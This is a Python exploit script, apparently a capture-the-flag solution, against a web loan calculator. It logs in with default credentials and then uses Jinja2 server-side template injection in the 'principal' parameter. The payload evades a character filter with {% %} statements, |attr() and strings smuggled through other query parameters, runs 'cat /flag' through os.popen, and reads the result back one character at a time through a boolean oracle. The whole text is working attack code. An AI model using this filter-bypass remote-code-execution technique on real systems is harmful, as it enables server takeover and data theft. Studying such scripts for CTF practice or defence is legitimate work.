import sys, re, urllib.request, urllib.parse, http.cookiejar
base = sys.argv[1].rstrip('/')
cj = http.cookiejar.CookieJar()
op = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj))
# default creds test:test (HTML comment on login page)
op.open(base + '/login', urllib.parse.urlencode({'username': 'test', 'password': 'test'}).encode()).read()
# Jinja2 SSTI in 'principal' with {{ }} [ ] _ . forbidden and a numeric-only output check.
# Use {% %} statements, |attr() and strings smuggled through other query parameters; boolean oracle "1" / "".
tpl = ("{% set g=request|attr('args')|attr('get') %}"
       "{% set os=lipsum|attr(g('gl'))|attr('get')('os') %}"
       "{% set out=os|attr('popen')(g('c'))|attr('read')() %}"
       "{% if out|attr('startswith')(g('p')) %}1{% endif %}")
def test(prefix):
    q = urllib.parse.urlencode({'principal': tpl, 'payment': '1', 'term': '1',
                                'gl': '__globals__', 'c': 'cat /flag', 'p': prefix})
    body = op.open(base + '/total_loan_payments?' + q).read().decode(errors='replace')
    return '"loan_principal": "1"' in body
flag = 'FLAG{'
if not test(flag):
    sys.exit(1)
alphabet = '0123456789abcdef}ABCDEFGHIJKLMNOPQRSTUVWXYZghijklmnopqrstuvwxyz_-'
while not flag.endswith('}'):
    for ch in alphabet:
        if test(flag + ch):
            flag += ch; break
    else:
        sys.exit(1)
print(flag)
